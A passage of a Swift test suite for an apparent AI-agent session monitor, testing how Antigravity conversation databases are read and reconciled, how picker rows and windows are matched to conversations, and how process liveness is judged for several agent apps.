                conversation_id TEXT PRIMARY KEY,
                title TEXT NOT NULL DEFAULT '',
                parent_conversation_id TEXT NOT NULL DEFAULT '',
                status TEXT NOT NULL DEFAULT '',
                not_fully_idle INTEGER NOT NULL DEFAULT 0,
                killed INTEGER NOT NULL DEFAULT 0,
                raw_summary BLOB,
                last_modified_time TEXT NOT NULL DEFAULT ''
            );
            INSERT INTO conversation_summaries VALUES ('killed-sub', '', 'parent-1', 'CASCADE_RUN_STATUS_IDLE', 0, 1, NULL, '2026-11-29 07:07:55.552543+00:00');
            INSERT INTO conversation_summaries VALUES ('short-frac', 'Short', '', 'CASCADE_RUN_STATUS_IDLE', 0, 0, NULL, '2026-11-29 06:58:28.2621+00:00');
            INSERT INTO conversation_summaries VALUES ('plain-ts', 'Plain', '', 'CASCADE_RUN_STATUS_RUNNING', 1, 0, NULL, '2026-11-29 07:07:55+00:00');
            INSERT INTO conversation_summaries VALUES ('zero-ts', 'Zero', '', 'CASCADE_RUN_STATUS_IDLE', 0, 0, NULL, '0001-01-01 00:00:00+00:00');
            """
        #expect(sqlite3_exec(db, sql, nil, nil, nil) == SQLITE_OK)
        sqlite3_close(db)

        let index = AntigravityIndex()
        let killed = index.lookup(conversationId: "killed-sub", in: dbURL)
        #expect(killed?.killed == true)
        #expect(killed?.isFullyIdle == false)
        #expect(killed?.isBackgroundWorking == false)
        #expect(killed?.lastModifiedAt != nil)
        #expect(abs((killed?.lastModifiedAt?.timeIntervalSince1970 ?? 0) - 1_795_936_075.552) < 0.01)

        let shortFrac = index.lookup(conversationId: "short-frac", in: dbURL)
        #expect(shortFrac?.isFullyIdle == true)
        #expect(abs((shortFrac?.lastModifiedAt?.timeIntervalSince1970 ?? 0) - 1_795_935_508.262) < 0.01)

        let plain = index.lookup(conversationId: "plain-ts", in: dbURL)
        #expect(plain?.isFullyIdle == false)
        #expect(plain?.isBackgroundWorking == true)
        #expect(abs((plain?.lastModifiedAt?.timeIntervalSince1970 ?? 0) - 1_795_936_075.0) < 0.01)

        // Go zero time (`0001-01-01 00:00:00+00:00`) is ignored as nil.
        let zero = index.lookup(conversationId: "zero-ts", in: dbURL)
        #expect(zero?.isFullyIdle == true)
        #expect(zero?.lastModifiedAt == nil)
    }

    @Test func antigravityReconcileEndsKilledSubagentsAndWorkers() {
        let base = Date(timeIntervalSince1970: 1_795_935_600)
        let killedAt = base.addingTimeInterval(253)
        let now = base.addingTimeInterval(6000)

        // 1. Stuck subagent killed via `manage_subagents(kill)` (shared live language_server PID).
        var sub = SessionState(agent: .antigravity, sessionId: "sub-killed", at: base)
        sub.parentId = "antigravity:parent-1"
        sub.agentPid = 5094
        sub = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "sub-killed", at: base,
                                              kind: .toolStart(id: "t1", name: "run_command", input: .object(["CommandLine": .string("ifconfig")])),
                                              agentPid: 5094), to: sub)
        sub = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "sub-killed", at: base.addingTimeInterval(1),
                                              kind: .toolEnd(id: "t1", name: "run_command", output: "ok", isError: false),
                                              agentPid: 5094), to: sub)
        sub = StuckDetector.evaluate(sub, now: base.addingTimeInterval(400), config: StuckConfig(), isAlive: { $0 == 5094 })!
        #expect(sub.status == .stuck)

        let killedSummary = AntigravitySummary(
            title: "DJOneHub Reliability Auditor",
            parentId: "parent-1",
            status: "CASCADE_RUN_STATUS_IDLE",
            notFullyIdle: false,
            killed: true,
            lastModifiedAt: killedAt
        )
        let ended = AntigravityIndex.reconcile(sub, summary: killedSummary, now: now, isAlive: { $0 == 5094 })
        #expect(ended?.status == .ended)
        #expect(ended?.stuckReason == nil)
        #expect(ended?.lastEventAt == killedAt)
        #expect(Alerts.between(sub, ended!) == nil)
        // Idempotent once ended.
        #expect(AntigravityIndex.reconcile(ended!, summary: killedSummary, now: now, isAlive: { $0 == 5094 }) == nil)

        // 2. Running subagent killed mid-tool + held on background task -> ends tool and goes `.ended` (no `.done` alert).
        var midTool = SessionState(agent: .antigravity, sessionId: "sub-tool", at: base)
        midTool.parentId = "antigravity:parent-1"
        midTool.backgroundTasks = [AntigravityIndex.backgroundTaskId]
        midTool = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "sub-tool", at: base,
                                                  kind: .toolStart(id: "t2", name: "run_command", input: .null),
                                                  agentPid: 5094), to: midTool)
        let midEnded = AntigravityIndex.reconcile(midTool, summary: killedSummary, now: killedAt, isAlive: { $0 == 5094 })
        #expect(midEnded?.status == .ended)
        #expect(midEnded?.runningTools.isEmpty == true)
        #expect(midEnded?.tools.last?.endedAt == killedAt)
        #expect(midEnded?.backgroundTasks == nil)
        #expect(Alerts.between(midTool, midEnded!) == nil)

        // 3. Needs-input subagent killed -> clears attention and goes `.ended`.
        var asking = SessionState(agent: .antigravity, sessionId: "sub-ask", at: base)
        asking.parentId = "antigravity:parent-1"
        asking = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "sub-ask", at: base,
                                                 kind: .needsInput("Approve?"), agentPid: 5094), to: asking)
        let askEnded = AntigravityIndex.reconcile(asking, summary: killedSummary, now: killedAt, isAlive: { $0 == 5094 })
        #expect(askEnded?.status == .ended)
        #expect(askEnded?.needsInputMessage == nil)

        // 4. Idle subagent killed during linger -> immediately `.ended` so it drops from parent card.
        var idleSub = SessionState(agent: .antigravity, sessionId: "sub-idle", at: base)
        idleSub.parentId = "antigravity:parent-1"
        idleSub = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "sub-idle", at: base,
                                                  kind: .invocationStart(prompt: nil)), to: idleSub)
        idleSub = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "sub-idle", at: base.addingTimeInterval(5),
                                                  kind: .turnEnd(lastMessage: nil)), to: idleSub)
        #expect(idleSub.status == .idle)
        let idleSubEnded = AntigravityIndex.reconcile(idleSub, summary: killedSummary, now: killedAt, isAlive: { $0 == 5094 })
        #expect(idleSubEnded?.status == .ended)

        // 5. Already-idle top-level session is left untouched so pending review state is never wiped.
        var idleTop = SessionState(agent: .antigravity, sessionId: "top-idle", at: base)
        idleTop = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "top-idle", at: base,
                                                  kind: .invocationStart(prompt: "hi")), to: idleTop)
        idleTop = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "top-idle", at: base.addingTimeInterval(5),
                                                  kind: .turnEnd(lastMessage: nil)), to: idleTop)
        #expect(AntigravityIndex.reconcile(idleTop, summary: killedSummary, now: killedAt, isAlive: { $0 == 5094 }) == nil)
    }

    @Test func antigravityReconcileSettlesMissedStopAndBackgroundHolds() {
        let base = Date(timeIntervalSince1970: 1_795_936_000)

        var s = SessionState(agent: .antigravity, sessionId: "ag-miss", at: base)
        s = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "ag-miss", at: base,
                                            kind: .invocationStart(prompt: "Audit"), agentPid: 5094), to: s)
        s = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "ag-miss", at: base.addingTimeInterval(10),
                                            kind: .toolStart(id: "t1", name: "read_file", input: .null), agentPid: 5094), to: s)
        s = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "ag-miss", at: base.addingTimeInterval(11),
                                            kind: .toolEnd(id: "t1", name: "read_file", output: "ok", isError: false), agentPid: 5094), to: s)

        // Stale DB row from before lastEventAt + 1 s (e.g. new turn before DB flushes RUNNING): must NOT settle.
        let staleIdle = AntigravitySummary(status: "CASCADE_RUN_STATUS_IDLE", notFullyIdle: false, killed: false,
                                           lastModifiedAt: base.addingTimeInterval(11.5))
        #expect(AntigravityIndex.reconcile(s, summary: staleIdle, now: base.addingTimeInterval(60), isAlive: { $0 == 5094 }) == nil)

        // Fresh DB idle within grace window (< 15 s): waits so a real `Stop` / `USER_CANCELED` hook wins.
        let freshIdle = AntigravitySummary(status: "CASCADE_RUN_STATUS_IDLE", notFullyIdle: false, killed: false,
                                           lastModifiedAt: base.addingTimeInterval(20))
        #expect(AntigravityIndex.reconcile(s, summary: freshIdle, now: base.addingTimeInterval(30), isAlive: { $0 == 5094 }) == nil)

        // Still running or holding background work: must NOT settle.
        let stillRunning = AntigravitySummary(status: "CASCADE_RUN_STATUS_RUNNING", notFullyIdle: true, killed: false,
                                              lastModifiedAt: base.addingTimeInterval(20))
        #expect(AntigravityIndex.reconcile(s, summary: stillRunning, now: base.addingTimeInterval(60), isAlive: { $0 == 5094 }) == nil)
        let bgWorking = AntigravitySummary(status: "CASCADE_RUN_STATUS_IDLE", notFullyIdle: true, killed: false,
                                           lastModifiedAt: base.addingTimeInterval(20))
        #expect(AntigravityIndex.reconcile(s, summary: bgWorking, now: base.addingTimeInterval(60), isAlive: { $0 == 5094 }) == nil)

        // Tool in flight (e.g. awaiting Antigravity UI approval): must NOT settle.
        let withTool = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "ag-miss", at: base.addingTimeInterval(12),
                                                       kind: .toolStart(id: "t2", name: "run_command", input: .null), agentPid: 5094), to: s)
        #expect(AntigravityIndex.reconcile(withTool, summary: freshIdle, now: base.addingTimeInterval(60), isAlive: { $0 == 5094 }) == nil)

        // Needs input (`ask_question` / `ask_permission`): must NOT settle.
        let asking = SessionReducer.apply(AgentEvent(agent: .antigravity, sessionId: "ag-miss", at: base.addingTimeInterval(12),
                                                     kind: .needsInput("Pick one"), agentPid: 5094), to: s)
        #expect(AntigravityIndex.reconcile(asking, summary: freshIdle, now: base.addingTimeInterval(60), isAlive: { $0 == 5094 }) == nil)

        // Past grace window with no running tools and `lastModifiedAt > lastEventAt + 1 s`: settles cleanly to `.idle`.
        let settled = AntigravityIndex.reconcile(s, summary: freshIdle, now: base.addingTimeInterval(40), isAlive: { $0 == 5094 })
        #expect(settled?.status == .idle)
        #expect(settled?.turns.last?.endedAt == base.addingTimeInterval(20))
        #expect(settled?.lastEventAt == base.addingTimeInterval(11))

        // Idle session whose DB still reports `not_fully_idle = 1` with live process re-holds as running, then settles when cleared.
        let reheld = AntigravityIndex.reconcile(settled!, summary: bgWorking, now: base.addingTimeInterval(45), isAlive: { $0 == 5094 })
        #expect(reheld?.status == .running)
        #expect(reheld?.backgroundTasks == [AntigravityIndex.backgroundTaskId])
        let released = AntigravityIndex.reconcile(reheld!, summary: freshIdle, now: base.addingTimeInterval(50), isAlive: { $0 == 5094 })
        #expect(released?.status == .idle)
        #expect(released?.backgroundTasks == nil)
    }

    @Test func antigravityIndexResolvesProjectDisplayNamesAndOutsideOfProject() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("yaak-ag-proj-\(UUID().uuidString)")
        let agDir = dir.appendingPathComponent(".gemini/antigravity")
        try FileManager.default.createDirectory(at: agDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }

        let dbURL = agDir.appendingPathComponent("conversation_summaries.db")
        var db: OpaquePointer?
        #expect(sqlite3_open(dbURL.path, &db) == SQLITE_OK)
        let ddl = """
            CREATE TABLE conversation_summaries (
                conversation_id TEXT PRIMARY KEY,
                title TEXT NOT NULL DEFAULT '',
                parent_conversation_id TEXT NOT NULL DEFAULT '',
                status TEXT NOT NULL DEFAULT '',
                not_fully_idle INTEGER NOT NULL DEFAULT 0,
                killed INTEGER NOT NULL DEFAULT 0,
                raw_summary BLOB,
                last_modified_time TEXT NOT NULL DEFAULT '',
                project_id TEXT NOT NULL DEFAULT '',
                workspace_uris TEXT NOT NULL DEFAULT ''
            );
            CREATE TABLE conversations_fts (
                conversation_id TEXT,
                chunk_index INTEGER,
                project TEXT
            );
            CREATE TABLE conversation_parents (
                conversation_id TEXT PRIMARY KEY,
                parent_id TEXT NOT NULL
            ) WITHOUT ROWID;
            INSERT INTO conversation_summaries VALUES ('out-1', 'AGYCLI Plugin PR Review', '', 'CASCADE_RUN_STATUS_IDLE', 1, 0, NULL, '2026-11-29 04:43:50+00:00', 'outside-of-project', '');
            INSERT INTO conversation_summaries VALUES ('out-ws', 'Standalone Folder Task', '', 'CASCADE_RUN_STATUS_IDLE', 0, 0, NULL, '2026-11-29 05:00:00+00:00', 'outside-of-project', '["file:///Users/artrix/GitHub/My%20Tool"]');
            INSERT INTO conversation_summaries VALUES ('empty-pid', 'Empty Project Id Task', '', 'CASCADE_RUN_STATUS_IDLE', 0, 0, NULL, '2026-11-29 05:05:00+00:00', '', '');
            INSERT INTO conversation_summaries VALUES ('proj-old', 'Older Thread', '', 'CASCADE_RUN_STATUS_IDLE', 0, 0, NULL, '2026-11-28 08:00:00+00:00', 'proj-sp', '');
            INSERT INTO conversation_summaries VALUES ('proj-1', '有机CMF设计', '', 'CASCADE_RUN_STATUS_RUNNING', 1, 0, NULL, '2026-11-29 08:00:00+00:00', 'proj-sp', '');
            INSERT INTO conversation_summaries VALUES ('proj-new', 'Brand New Thread', '', 'CASCADE_RUN_STATUS_RUNNING', 1, 0, NULL, '2026-11-29 08:05:00+00:00', 'proj-sp', '');
            INSERT INTO conversation_summaries VALUES ('proj-unindexed', 'Unindexed Project Thread', '', 'CASCADE_RUN_STATUS_IDLE', 0, 0, NULL, '2026-11-29 08:06:00+00:00', 'proj-fresh', '');
            INSERT INTO conversations_fts VALUES ('proj-old', -1, 'OldScentName');
            INSERT INTO conversations_fts VALUES ('proj-1', -1, 'ScentPlanet');
            INSERT INTO conversations_fts VALUES ('proj-1', 0, '');
            INSERT INTO conversation_parents VALUES ('btw-in-proj', 'proj-1');
            INSERT INTO conversation_parents VALUES ('btw-in-out', 'out-1');
            """
        #expect(sqlite3_exec(db, ddl, nil, nil, nil) == SQLITE_OK)
        sqlite3_close(db)

        let index = AntigravityIndex()

        // Outside-of-project without workspace reports nil projectName and hasUnknownProject == false.
        let outTarget = index.jumpTarget(of: "out-1", in: dbURL)
        #expect(outTarget == AntigravityJumpTarget(
            conversationId: "out-1",
            conversationTitle: "AGYCLI Plugin PR Review",
            projectName: nil,
            hasUnknownProject: false,
            sideQuestionTitle: nil
        ))

        // Standalone conversation with a workspace folder resolves the decoded folder basename.
        let wsTarget = index.jumpTarget(of: "out-ws", in: dbURL)
        #expect(wsTarget.projectName == "My Tool")
        #expect(wsTarget.hasUnknownProject == false)

        // Empty project_id behaves like standalone without workspace.
        let emptyTarget = index.jumpTarget(of: "empty-pid", in: dbURL)
        #expect(emptyTarget.projectName == nil)
        #expect(emptyTarget.hasUnknownProject == false)

        // Renamed project picks the newest conversation's display name (`ScentPlanet`, not `OldScentName`),
        // ignores body chunks (`chunk_index = 0`), and propagates to sibling conversations in the same project_id.
        let projTarget = index.jumpTarget(of: "proj-1", in: dbURL)
        #expect(projTarget.projectName == "ScentPlanet")
        #expect(projTarget.hasUnknownProject == false)

        let newSiblingTarget = index.jumpTarget(of: "proj-new", in: dbURL)
        #expect(newSiblingTarget.projectName == "ScentPlanet")
        #expect(newSiblingTarget.hasUnknownProject == false)

        // Unindexed project has nil projectName and hasUnknownProject == true.
        let freshTarget = index.jumpTarget(of: "proj-unindexed", in: dbURL)
        #expect(freshTarget.projectName == nil)
        #expect(freshTarget.hasUnknownProject == true)

        // `/btw` side questions inherit their host conversation's project metadata.
        #expect(index.jumpTarget(of: "btw-in-proj", in: dbURL).projectName == "ScentPlanet")
        #expect(index.jumpTarget(of: "btw-in-out", in: dbURL).projectName == nil)
        #expect(index.jumpTarget(of: "btw-in-out", in: dbURL).hasUnknownProject == false)

        // `pickerContext` preserves exact known project, unindexed project flag, and standalone no-subtitle.
        #expect(AntigravityPickerMatch.pickerContext(target: projTarget, sessionProject: "sp-embedded") == ("ScentPlanet", false))
        #expect(AntigravityPickerMatch.pickerContext(target: outTarget, sessionProject: "ignored") == (nil, false))
        #expect(AntigravityPickerMatch.pickerContext(target: freshTarget, sessionProject: nil) == (nil, true))
        #expect(AntigravityPickerMatch.pickerContext(target: nil, sessionProject: "YaaKanban") == ("YaaKanban", false))
    }

    @Test func antigravityPickerMatchHandlesLeafAndStructuredRows() {
        typealias Candidate = AntigravityPickerMatch.Candidate

        // 1. Active leaf row for an outside-of-project conversation (real regression: `AGYCLI Plugin PR Review 4h`).
        #expect(AntigravityPickerMatch.score(
            rowText: "AGYCLI Plugin PR Review 4h",
            childTexts: [],
            title: "AGYCLI Plugin PR Review",
            project: nil,
            hasUnknownProject: false
        ) == 4)
        #expect(AntigravityPickerMatch.score(
            rowText: "评估 djonehub 4G 接入可靠性 now",
            childTexts: [],
            title: "评估 djonehub 4G 接入可靠性",
            project: nil,
            hasUnknownProject: false
        ) == 4)

        // Outside-of-project must reject longer titles that merely share a prefix.
        #expect(AntigravityPickerMatch.score(
            rowText: "AGYCLI Plugin PR Review Followup 2h",
            childTexts: [],
            title: "AGYCLI Plugin PR Review",
            project: nil,
            hasUnknownProject: false
        ) == nil)

        // 2. Known-project leaf rows: match exact project, worktree, archived buttons, and reject prefix collisions.
        #expect(AntigravityPickerMatch.score(
            rowText: "有机CMF设计 ScentPlanet 14m",
            childTexts: [],
            title: "有机CMF设计",
            project: "ScentPlanet"
        ) == 4)
        #expect(AntigravityPickerMatch.score(
            rowText: "有机CMF设计 ScentPlanet feat/x 14m",
            childTexts: [],
            title: "有机CMF设计",
            project: "ScentPlanet"
        ) == 4)
        #expect(AntigravityPickerMatch.score(
            rowText: "Old Thread ScentPlanet Delete Unarchive 3d",
            childTexts: [],
            title: "Old Thread",
            project: "ScentPlanet"
        ) == 4)
        #expect(AntigravityPickerMatch.score(
            rowText: "Old Thread Delete Unarchive 3d",
            childTexts: [],
            title: "Old Thread",
            project: nil
        ) == 4)
        // Must NEVER false-positive on prefix-colliding longer titles even with allowFallback == true.
        for wrong in ["DS-160 Form Review ScentPlanet 16h", "DS-160 Review ScentPlanet 16h", "DS-160 Form Review 16h"] {
            #expect(AntigravityPickerMatch.bestIndex(
                candidates: [Candidate(rowText: wrong)],
                title: "DS-160",
                project: "ScentPlanet",
                hasUnknownProject: false,
                allowFallback: true
            ) == nil)
        }

        // 3. Highlight-split childTexts (Antigravity wraps matched tokens in fuzzy-match spans).
        #expect(AntigravityPickerMatch.score(
            rowText: "AGYCLI Plugin PR Review 4h",
            childTexts: ["AGYCLI", "Plugin", "PR", "Review", "4h"],
            title: "AGYCLI Plugin PR Review",
            project: nil
        ) == 4)
        // Highlight-split longer title must still be rejected.
        #expect(AntigravityPickerMatch.score(
            rowText: "DS-160 Form Review ScentPlanet 16h",
            childTexts: ["DS-160", "Form Review", "ScentPlanet", "16h"],
            title: "DS-160",
            project: "ScentPlanet"
        ) == nil)

        // 4. FTS body snippet rows.
        #expect(AntigravityPickerMatch.score(
            rowText: "有机CMF设计 ScentPlanet ...matched body snippet... 14m",
            childTexts: [],
            title: "有机CMF设计",
            project: "ScentPlanet"
        ) == 3)
        let outsideSnippet = [Candidate(rowText: "AGYCLI Plugin PR Review ...matched body... 4h")]
        #expect(AntigravityPickerMatch.bestIndex(candidates: outsideSnippet, title: "AGYCLI Plugin PR Review", project: nil, allowFallback: false) == nil)
        #expect(AntigravityPickerMatch.bestIndex(candidates: outsideSnippet, title: "AGYCLI Plugin PR Review", project: nil, allowFallback: true) == 0)

        // 5. Multi-child structured rows: never match project badge as title; never accept known-wrong project.
        #expect(AntigravityPickerMatch.score(
            rowText: "接入飞书 CLI LY-Analysis 2m",
            childTexts: ["接入飞书 CLI", "LY-Analysis", "2m"],
            title: "接入飞书 CLI",
            project: "LY-Analysis"
        ) == 4)
        #expect(AntigravityPickerMatch.score(
            rowText: "Fix bug YaaKanban 2m",
            childTexts: ["Fix bug", "YaaKanban", "2m"],
            title: "YaaKanban",
            project: "YaaKanban"
        ) == nil)
        #expect(AntigravityPickerMatch.score(
            rowText: "Weekly Review Alpha 1h",
            childTexts: ["Weekly Review", "Alpha", "1h"],
            title: "Weekly Review",
            project: "Beta"
        ) == nil)
        // Outside-of-project must reject in-project duplicate even when timestamp is missing.
        #expect(AntigravityPickerMatch.score(
            rowText: "Weekly Review Alpha",
            childTexts: ["Weekly Review", "Alpha"],
            title: "Weekly Review",
            project: nil
        ) == nil)

        // Duplicate titles across different projects pick the exact matching project row.
        let dupes = [
            Candidate(rowText: "Weekly Review Alpha 1h", childTexts: ["Weekly Review", "Alpha", "1h"]),
            Candidate(rowText: "Weekly Review Beta 3h", childTexts: ["Weekly Review", "Beta", "3h"]),
        ]
        #expect(AntigravityPickerMatch.bestIndex(candidates: dupes, title: "Weekly Review", project: "Beta") == 1)

        // Known-project target waits past 80ms before falling back to a no-project Score-3 duplicate.
        let noProjDupe = [Candidate(rowText: "Weekly Review 1h")]
        #expect(AntigravityPickerMatch.bestIndex(candidates: noProjDupe, title: "Weekly Review", project: "Beta", allowFallback: false) == nil)
        #expect(AntigravityPickerMatch.bestIndex(candidates: noProjDupe, title: "Weekly Review", project: "Beta", allowFallback: true) == 0)

        // 6. Unindexed project fallback (including 3-word project display names) only fires when allowed and unique.
        let singleUnknownProj = [
            Candidate(rowText: "Brand New Thread Apple Golf Lab 14m", childTexts: []),
        ]
        #expect(AntigravityPickerMatch.bestIndex(candidates: singleUnknownProj, title: "Brand New Thread", project: nil, hasUnknownProject: true, allowFallback: false) == nil)
        #expect(AntigravityPickerMatch.bestIndex(candidates: singleUnknownProj, title: "Brand New Thread", project: nil, hasUnknownProject: true, allowFallback: true) == 0)

        let ambiguousUnknownProj = [
            Candidate(rowText: "DS-160 Alpha 1h", childTexts: []),
            Candidate(rowText: "DS-160 Beta 2h", childTexts: []),
        ]
        #expect(AntigravityPickerMatch.bestIndex(candidates: ambiguousUnknownProj, title: "DS-160", project: nil, hasUnknownProject: true, allowFallback: true) == nil)

        // 7. Whitespace collapsing, invalid dates, pagination rows, and supported relative-age formats.
        #expect(AntigravityPickerMatch.score(rowText: "Fix bug 2h", title: "Fix  bug", project: nil) == 4)
        #expect(AntigravityPickerMatch.score(rowText: "Sprint Oct 99", title: "Sprint", project: nil) == nil)
        #expect(AntigravityPickerMatch.score(rowText: "Show 3 more...", title: "Show", project: nil) == nil)
        for age in ["now", "just now", "yesterday", "45s", "2m", "4h", "1d", "3w", "2mo", "1y", "5m ago", "Oct 25", "Nov 29, 2026", "2026-11-29"] {
            #expect(AntigravityPickerMatch.score(rowText: "Test Thread \(age)", title: "Test Thread", project: nil) == 4)
        }

        // 8. Real live regression: CJK + alphanumeric title hidden behind "Show N More" in a project,
        //    including unselected highlight-split CJK spans when `rowText` is absent.
        #expect(AntigravityPickerMatch.score(
            rowText: "3D全场景融合优化方案 LY-Analysis 1d",
            childTexts: ["3D全场景融合优化方案", "LY-Analysis", "1d"],
            title: "3D全场景融合优化方案",
            project: "LY-Analysis"
        ) == 4)
        #expect(AntigravityPickerMatch.score(
            rowText: nil,
            childTexts: ["3D", "全场景", "融合优化方案", "LY-Analysis", "1d"],
            title: "3D全场景融合优化方案",
            project: "LY-Analysis"
        ) == 4)
        // Outside-of-project must never swallow a project badge into a concatenated title.
        #expect(AntigravityPickerMatch.score(
            rowText: nil,
            childTexts: ["A", "B", "1h"],
            title: "AB",
            project: nil
        ) == nil)
        #expect(AntigravityPickerMatch.query(forTitle: "  3D全场景融合优化方案\n") == "conversations:3D全场景融合优化方案")
        #expect(AntigravityPickerMatch.query(forTitle: "Line 1\n  Line\t2 ") == "conversations:Line 1 Line 2")
    }

    @Test func antigravityWindowMatchPrefersHubURLOverTitle() {
        let targetId = "48f78fc6-4ae6-4dce-8a75-df3dcd1df5d3"
        let otherId = "6fcca053-384b-4c95-a001-7249641ffc71"

        // Authoritative Hub URL matches even when the title is missing or renamed.
        #expect(AntigravityWindowMatch.showsConversation(
            windowTitle: "Some Other Title - LY-Analysis",
            hubURLs: ["https://127.0.0.1:49173/c/\(targetId)?project=df50b2f6-f2f7-4fe8-a904-78f0f20008c9"],
            conversationId: targetId,
            conversationTitle: nil
        ))

        // Different Hub URL rejects even when another conversation shares the exact same title.
        #expect(!AntigravityWindowMatch.showsConversation(
            windowTitle: "Weekly Review - Alpha - Antigravity",
            hubURLs: ["https://127.0.0.1:49173/c/\(otherId)?project=alpha"],
            conversationId: targetId,
            conversationTitle: "Weekly Review"
        ))

        // Non-conversation Hub routes (Home `/`, `/settings`) reject even if a thread shares that title.
        #expect(!AntigravityWindowMatch.showsConversation(
            windowTitle: "Antigravity",
            hubURLs: ["https://127.0.0.1:49173/"],
            conversationId: targetId,
            conversationTitle: "Antigravity"
        ))
        #expect(!AntigravityWindowMatch.showsConversation(
            windowTitle: "Settings - Antigravity",
            hubURLs: ["https://127.0.0.1:49173/settings"],
            conversationId: targetId,
            conversationTitle: "Settings"
        ))

        // Falls back to window title (including whitespace normalization and macOS "..." truncation)
        // only when no Hub URL is exposed yet (e.g. cold AX).
        #expect(AntigravityWindowMatch.showsConversation(
            windowTitle: "3D全场景融合优化方案 - LY-Analysis - Antigravity",
            hubURLs: [],
            conversationId: targetId,
            conversationTitle: "3D全场景融合优化方案"
        ))
        #expect(AntigravityWindowMatch.showsConversation(
            windowTitle: "Line 1 Line 2 - LY-Analysis - Antigravity",
            hubURLs: [],
            conversationId: targetId,
            conversationTitle: "Line 1\nLine 2"
        ))
        #expect(AntigravityWindowMatch.showsConversation(
            windowTitle: "Garmin R10接入球速采集页 - LY-An...",
            hubURLs: [],
            conversationId: targetId,
            conversationTitle: "Garmin R10接入球速采集页"
        ))
        #expect(!AntigravityWindowMatch.showsConversation(
            windowTitle: "Antigravity",
            hubURLs: [],
            conversationId: targetId,
            conversationTitle: "Antigravity"
        ))
        #expect(!AntigravityWindowMatch.showsConversation(
            windowTitle: "Garmin R10接入球速采集页 - LY-An...",
            hubURLs: [],
            conversationId: targetId,
            conversationTitle: "3D全场景融合优化方案"
        ))
    }

    @Test func desktopAppLivenessFollowsHostAppNotStalePid() {
        let t0 = Date(timeIntervalSince1970: 1_760_000_000)

        // Pre-reboot Antigravity Desktop App conversation: old language_server PID (5094) is dead,
        // while Antigravity.app is running again after reboot. Must NOT be reported as gone.
        var agApp = SessionState(agent: .antigravity, sessionId: "9ac0bd04-b1e0-4000-8000-000000000001", at: t0)
        agApp.status = .idle
        agApp.agentPid = 5094
        agApp.transcriptPath = "/Users/me/.gemini/antigravity/brain/9ac0bd04/transcript.jsonl"
        #expect(agApp.isAntigravityApp)
        #expect(!agApp.isGone(isProcessAlive: { _ in false }, isHostAppRunning: { true }))
        // When Antigravity.app is actually quit, it IS gone — even if another OS process reused the old PID.
        #expect(agApp.isGone(isProcessAlive: { _ in true }, isHostAppRunning: { false }))
        // Explicitly killed/ended Antigravity session stays gone even while the app runs.
        var agEnded = agApp
        agEnded.status = .ended
        #expect(agEnded.isGone(isProcessAlive: { _ in true }, isHostAppRunning: { true }))

        // Antigravity IDE follows the same host-app rule.
        var agIDE = agApp
        agIDE.transcriptPath = "/Users/me/.gemini/antigravity-ide/brain/9ac0bd04/transcript.jsonl"
        #expect(agIDE.isAntigravityApp)
        #expect(!agIDE.isGone(isProcessAlive: { _ in false }, isHostAppRunning: { true }))
        #expect(agIDE.isGone(isProcessAlive: { _ in true }, isHostAppRunning: { false }))

        // Antigravity CLI (`agy`) is a per-session process: dead PID MUST still be gone even if Antigravity.app runs.
        var agCLI = agApp
        agCLI.transcriptPath = "/Users/me/.gemini/antigravity-cli/brain/9ac0bd04/transcript.jsonl"
        agCLI.terminal = TerminalContext(termProgram: "waveterm", waveBlockId: "b1")
        #expect(!agCLI.isAntigravityApp)
        #expect(agCLI.isGone(isProcessAlive: { _ in false }, isHostAppRunning: { true }))
        #expect(!agCLI.isGone(isProcessAlive: { $0 == 5094 }, isHostAppRunning: { false }))

        // Codex Desktop App shares one app-server PID across restarts: follows host app, not stale PID.
        var codexApp = SessionState(agent: .codex, sessionId: "01a201be-6429-7492-8ef4-f196c20f5149", at: t0)
        codexApp.status = .idle
        codexApp.agentPid = 63326
        codexApp.terminal = TerminalContext()
        #expect(codexApp.isCodexApp)
        #expect(!codexApp.isGone(isProcessAlive: { _ in false }, isHostAppRunning: { true }))
        #expect(codexApp.isGone(isProcessAlive: { _ in true }, isHostAppRunning: { false }))

        // Codex CLI (even in a terminal without TERM_PROGRAM, identified by tty) still checks agentPid.
        var codexCLI = codexApp
        codexCLI.terminal = TerminalContext(tty: "/dev/ttys003")
        #expect(!codexCLI.isCodexApp)
        #expect(codexCLI.isGone(isProcessAlive: { _ in false }, isHostAppRunning: { true }))
        #expect(!codexCLI.isGone(isProcessAlive: { $0 == 63326 }, isHostAppRunning: { false }))

        // Ordinary CLI agent (Claude Code) continues to follow agentPid.
        var claude = SessionState(agent: .claudeCode, sessionId: "s-1", at: t0)
        claude.status = .idle
        claude.agentPid = 42000
        #expect(claude.isGone(isProcessAlive: { _ in false }, isHostAppRunning: { true }))
        #expect(!claude.isGone(isProcessAlive: { $0 == 42000 }, isHostAppRunning: { false }))
    }
}

@Suite struct CursorIntegrationTests {
    private func cursor(_ event: String, _ payload: [String: JSONValue], at offset: TimeInterval = 0) -> HookEnvelope {
        var p = payload
        if p["conversation_id"] == nil { p["conversation_id"] = .string("b7de98fa-48df-487c-b726-e9418cf4e09c") }
        p["hook_event_name"] = .string(event)
        p["cursor_version"] = .string("3.25.9")
        return HookEnvelope(agent: .cursor, event: event, receivedAt: t0.addingTimeInterval(offset), payload: .object(p))
    }

    @Test func cursorIndexReadsComposerMetadataAndRefreshesOnWALUpdate() throws {
        let dir = URL(fileURLWithPath: "/tmp/yaak-cursor-idx-\(UUID().uuidString.prefix(8))")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let dbURL = dir.appendingPathComponent("state.vscdb")

        var db: OpaquePointer?
        #expect(sqlite3_open_v2(dbURL.path, &db, SQLITE_OPEN_CREATE | SQLITE_OPEN_READWRITE, nil) == SQLITE_OK)
